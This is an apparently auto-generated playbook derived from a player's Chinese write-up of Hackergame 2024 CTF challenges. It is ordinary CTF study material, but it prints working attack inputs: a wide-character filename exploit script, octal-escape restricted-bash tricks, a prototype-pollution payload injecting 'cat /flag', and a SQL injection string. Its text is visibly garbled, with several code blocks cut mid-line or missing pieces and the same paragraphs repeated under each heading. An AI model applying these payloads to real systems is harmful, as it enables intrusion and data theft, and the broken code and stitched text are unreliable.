# 风的影子

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-292FA9EA86B1BDCA`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/风的影子/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/风的影子/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

直接提交，把参数?pass=false改成?pass=true重新访问即可。 ~~这歌真洗脑，每天听几遍~~

## Concept

直接提交，把参数?pass=false改成?pass=true重新访问即可。 ~~这歌真洗脑，每天听几遍~~

## Objective

Reproduce the documented solution for 风的影子 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 签到
- 比大小王
- 不宽的宽字符
- 不宽的宽字符 (command 2)

## Tools

curl, netcat, python, pwntools, file, openssl, git, docker, z3

## Phases

### analysis: 签到

直接提交，把参数?pass=false改成?pass=true重新访问即可。 ~~这歌真洗脑，每天听几遍~~

Documented artifact:
Hackergame～🚩🎶哦Hackergame～🚩🎶哦Hackergame🚩🎶
有了你😙❤️🚩，生活美好😍🙏💐，没烦恼🤷🤤🎼
Hackergame传奇🌊🚩🧜‍♂️，奇妙至极✨🧞‍♂️
最棒比赛🤩👾🎮，人人赞叹你👍👍👍
如果卡关😖😭，那可不对🙅⭕️😝
今晚没拿flag🚩😨❓，我就会吼叫😱😱🙉
无论白天☀️🤤🚩，还是黑夜🌙😪💤
Hackergame的挑战让头脑清醒🤯🤯

### analysis: 比大小王

这题估计灵感来源于前段时间很火的大学生入侵小猿搜题事件 咦，这不是写脚本就行了？一开始我写了个JS脚本，试图在浏览器里直接给他过了，结果发现题目的刷新似乎存在延迟，我无论如何都没法在10秒内跑完全部题目。遂分析了一下接口，然后写了个Python脚本： 稍微处理了一下Cookie就过了。

```python
import json
import time
import requests

sess = requests.session()

headers = {
    'content-type': 'application/json',
    'cookie': 'Your cookie here'
}
game = sess.post('http://{target_ip}:12122/game', data=json.dumps({}), headers=headers).json()['values']

data = {'inputs': []}
for a, b in game:
    if a ')

time.sleep(5)
headers['cookie'] = f'session={sess.cookies["session"]}'
r = sess.post('http://{target_ip}:12122/submit', data=json.dumps(data), headers=headers)
print(r.json())
```

### analysis: 不宽的宽字符

题目源码如下： 不是很看得懂一些函数是在干什么，但通过拷问GPT，以及查找各种文档，发现其实所谓的“宽字符”就是把相邻两个普通字符的ascii码分为低位和高位拼在一起，作为一整个字符处理。而反过来把宽字符转为普通字符的时候则是做相反操作，并且C语言的char*是检测到\x0就直接截断了。 那么小A在后面拼的这一串you_cant_get_the_flag起到了什么作用呢？我反正没看出来。 于是写出脚本： 一开始试了Z:\theflag，然而没过，然后把反斜杠换成了两个正斜杠就过了。 所以这题小A到底试了什么文件名可以「测试过无误」的？

```cpp
#include 
#include 
#include 
#include 
#include 

int main()
{
    std::wcout  0 && inputBuffer[charsRead - 1] == L'\n')
    {
        inputBuffer[charsRead - 1] = L'\0'; // Null-terminate the string
        charsRead--;
    }

    // Convert to WIDE chars
    wchar_t buf[256] = { 0 };
    MultiByteToWideChar(CP_UTF8, 0, inputBuffer, -1, buf, sizeof(buf) / sizeof(wchar_t));

    std::wstring filename = buf;

    // Haha!
    filename += L"you_cant_get_the_flag";

    std::wifstream file;
    file.open((char*)filename.c_str());

    if (file.is_open() == false)
    {
        std::wcout << L"Failed to open the file!" << std::endl;
        return 3;
    }

    std::wstring flag;
    std::getline(file, flag);

    std::wcout << L"The flag is: " << flag << L". Congratulations!" << std::endl;

    return 0;
}
```

### analysis: 不宽的宽字符 (command 2)

题目源码如下： 不是很看得懂一些函数是在干什么，但通过拷问GPT，以及查找各种文档，发现其实所谓的“宽字符”就是把相邻两个普通字符的ascii码分为低位和高位拼在一起，作为一整个字符处理。而反过来把宽字符转为普通字符的时候则是做相反操作，并且C语言的char*是检测到\x0就直接截断了。 那么小A在后面拼的这一串you_cant_get_the_flag起到了什么作用呢？我反正没看出来。 于是写出脚本： 一开始试了Z:\theflag，然而没过，然后把反斜杠换成了两个正斜杠就过了。 所以这题小A到底试了什么文件名可以「测试过无误」的？

```python
from pwn import remote

ascii_bytes = [
    0x5A,  # 'Z'
    0x3A,  # ':'
    0x2f,  # '/'
    0x2f,  # '/'
    0x74,  # 't'
    0x68,  # 'h'
    0x65,  # 'e'
    0x66,  # 'f'
    0x6C,  # 'l'
    0x61,  # 'a'
    0x67   # 'g'
]

wchar_values = []
for i in range(0, len(ascii_bytes), 2):
    low_byte = ascii_bytes[i]
    high_byte = ascii_bytes[i+1] if i+1 < len(ascii_bytes) else 0x00
    wchar = (high_byte << 8) + low_byte
    wchar_values.append(wchar)

payload = ''.join(chr(wchar) for wchar in wchar_values).encode()
r = remote('{target_ip}', 14202)
r.sendlineafter(b'token: \n', b'TOKEN')
r.sendlineafter(b"I'll append 'you_cant_get_the_flag' to it:\r\n", payload)
print(r.recv())
```

### exploitation: PowerfulShell

很有意思的题，但我平时写bash写少了，对它的很多特性不太了解，因此卡到了第四天才解出这题。 源码如下： 在看源码之前我一直以为这是个Powershell题，比起bash，Powershell我就更不会了，因此我前两天根本没看这题。 然后我发现是个bash，那似乎还能做一下。 发现这题就是把很多字符都ban了，需要我们用仅剩的几个字符去运行起来cat /flag。 我一开始搜“execute bash without letters”，搜到了这个网页：https://www.reddit.com/r/hacking/comments/1bdjg9z/linux_shell_escape_execute_commands_without/ 发现楼主似乎在骗picoCTF的思路，笑死。 楼主表示可以用下面这个字符串代替命令ls 不过我们的题目ban了单引号，所以这个方法走不通。 然后我查了一下这个picoCTF的题，发现和我们这个题还是有点区别，限制的字符少了许多。 最后我开始翻bash特殊指令的文档（话说不应该一开始就这么做吗），发现bash可以用美元符号、花括号、冒号实现字符串切片，格

```bash
#!/bin/bash

FORBIDDEN_CHARS="'\";,.%^*?!@#%^&()> '
        if ! read input; then
            echo "EOF detected, exiting..."
            break
        fi
        if [[ $input =~ [$FORBIDDEN_CHARS] ]]; then
            echo "Not Powerful Enough :)"
            exit
        else
            eval $input
        fi
    done
}

PowerfulShell
```

### exploitation: PowerfulShell (command 2)

很有意思的题，但我平时写bash写少了，对它的很多特性不太了解，因此卡到了第四天才解出这题。 源码如下： 在看源码之前我一直以为这是个Powershell题，比起bash，Powershell我就更不会了，因此我前两天根本没看这题。 然后我发现是个bash，那似乎还能做一下。 发现这题就是把很多字符都ban了，需要我们用仅剩的几个字符去运行起来cat /flag。 我一开始搜“execute bash without letters”，搜到了这个网页：https://www.reddit.com/r/hacking/comments/1bdjg9z/linux_shell_escape_execute_commands_without/ 发现楼主似乎在骗picoCTF的思路，笑死。 楼主表示可以用下面这个字符串代替命令ls 不过我们的题目ban了单引号，所以这个方法走不通。 然后我查了一下这个picoCTF的题，发现和我们这个题还是有点区别，限制的字符少了许多。 最后我开始翻bash特殊指令的文档（话说不应该一开始就这么做吗），发现bash可以用美元符号、花括号、冒号实现字符串切片，格

```bash
$'\154'$'\163'
```

### exploitation: PowerfulShell (command 3)

很有意思的题，但我平时写bash写少了，对它的很多特性不太了解，因此卡到了第四天才解出这题。 源码如下： 在看源码之前我一直以为这是个Powershell题，比起bash，Powershell我就更不会了，因此我前两天根本没看这题。 然后我发现是个bash，那似乎还能做一下。 发现这题就是把很多字符都ban了，需要我们用仅剩的几个字符去运行起来cat /flag。 我一开始搜“execute bash without letters”，搜到了这个网页：https://www.reddit.com/r/hacking/comments/1bdjg9z/linux_shell_escape_execute_commands_without/ 发现楼主似乎在骗picoCTF的思路，笑死。 楼主表示可以用下面这个字符串代替命令ls 不过我们的题目ban了单引号，所以这个方法走不通。 然后我查了一下这个picoCTF的题，发现和我们这个题还是有点区别，限制的字符少了许多。 最后我开始翻bash特殊指令的文档（话说不应该一开始就这么做吗），发现bash可以用美元符号、花括号、冒号实现字符串切片，格

```bash
${s:start:length}
```

### analysis: Node.js is Web Scale

给了服务端源码： 发现cmds里有一些命令，但显然没有cat /flag，而我们又只能通过execute接口去执行命令，那要怎么办呢？ 注意到我们可以用set接口为current这个变量设定键值对，而JavaScript当中，通过点运算可以获取到的attribute，也可以通过中括号运算获取，赋值也是同理，这样想法就很自然了，这是一个ProtoType污染攻击。 我们直接set： 然后execute?cmd=catflag，即可获取flag。

```js
// server.js
const express = require("express");
const bodyParser = require("body-parser");
const path = require("path");
const { execSync } = require("child_process");

const app = express();
app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, "public")));

let cmds = {
  getsource: "cat server.js",
  test: "echo 'hello, world!'",
};

let store = {};

// GET /api/store - Retrieve the current KV store
app.get("/api/store", (req, res) => {
  res.json(store);
});

// POST /set - Set a key-value pair in the store
app.post("/set", (req, res) => {
  const { key, value } = req.body;

  const keys = key.split(".");
  let current = store;

  for (let i = 0; i  {
  const key = req.query.key;
  const keys = key.split(".");

  let current = store;
  for (let i = 0; i  {
  const key = req.query.cmd;
  const cmd = cmds[key];
  res.setHeader("content-type", "text/plain");
  res.send(execSync(cmd).toString());
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

// Start the server
const PORT = 3000;
app.listen(PORT, () => {
  console.log(`KV Service is running on port ${PORT}`);
});
```

### analysis: Node.js is Web Scale (command 2)

给了服务端源码： 发现cmds里有一些命令，但显然没有cat /flag，而我们又只能通过execute接口去执行命令，那要怎么办呢？ 注意到我们可以用set接口为current这个变量设定键值对，而JavaScript当中，通过点运算可以获取到的attribute，也可以通过中括号运算获取，赋值也是同理，这样想法就很自然了，这是一个ProtoType污染攻击。 我们直接set： 然后execute?cmd=catflag，即可获取flag。

Documented artifact:
{
    "key": "__proto__.catflag",
    "value": "cat /flag"
}

### analysis: 窥视未知

那么第二个flag会在哪里呢？根据小题名“窥视未知”，感觉这个没找到的flag像是藏在什么未知的地方（什么废话文学） 我看了好久题目，发现居然这题还有个附件可以下载。。。火速下载下来，发现一个函数： 这里的SQL语句居然是直接字符串拼接来的，那么自然可以SQL注入，然后注意到： 看来还有shown = false的对话，于是我们只要构造conversation_id： 即可找到flag2。 那么用同样的方法也可以找到flag1：

```python
@app.route("/view")
def view():
    conversation_id = request.args.get("conversation_id")
    results = execute_query(f"select title, contents from messages where id = '{conversation_id}'")
    return render_template("view.html", message=Message(None, results[0], results[1]))
```

### analysis: 窥视未知 (command 2)

那么第二个flag会在哪里呢？根据小题名“窥视未知”，感觉这个没找到的flag像是藏在什么未知的地方（什么废话文学） 我看了好久题目，发现居然这题还有个附件可以下载。。。火速下载下来，发现一个函数： 这里的SQL语句居然是直接字符串拼接来的，那么自然可以SQL注入，然后注意到： 看来还有shown = false的对话，于是我们只要构造conversation_id： 即可找到flag2。 那么用同样的方法也可以找到flag1：

```python
@app.route("/list")
def list():
    results = execute_query("select id, title from messages where shown = true", fetch_all=True)
    messages = [Message(m[0], m[1], None) for m in results]
    return render_template("list.html", messages=messages)
```

### analysis: 窥视未知 (command 3)

那么第二个flag会在哪里呢？根据小题名“窥视未知”，感觉这个没找到的flag像是藏在什么未知的地方（什么废话文学） 我看了好久题目，发现居然这题还有个附件可以下载。。。火速下载下来，发现一个函数： 这里的SQL语句居然是直接字符串拼接来的，那么自然可以SQL注入，然后注意到： 看来还有shown = false的对话，于是我们只要构造conversation_id： 即可找到flag2。 那么用同样的方法也可以找到flag1：

Documented artifact:
1' OR shown = false--

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/风的影子/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/风的影子/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
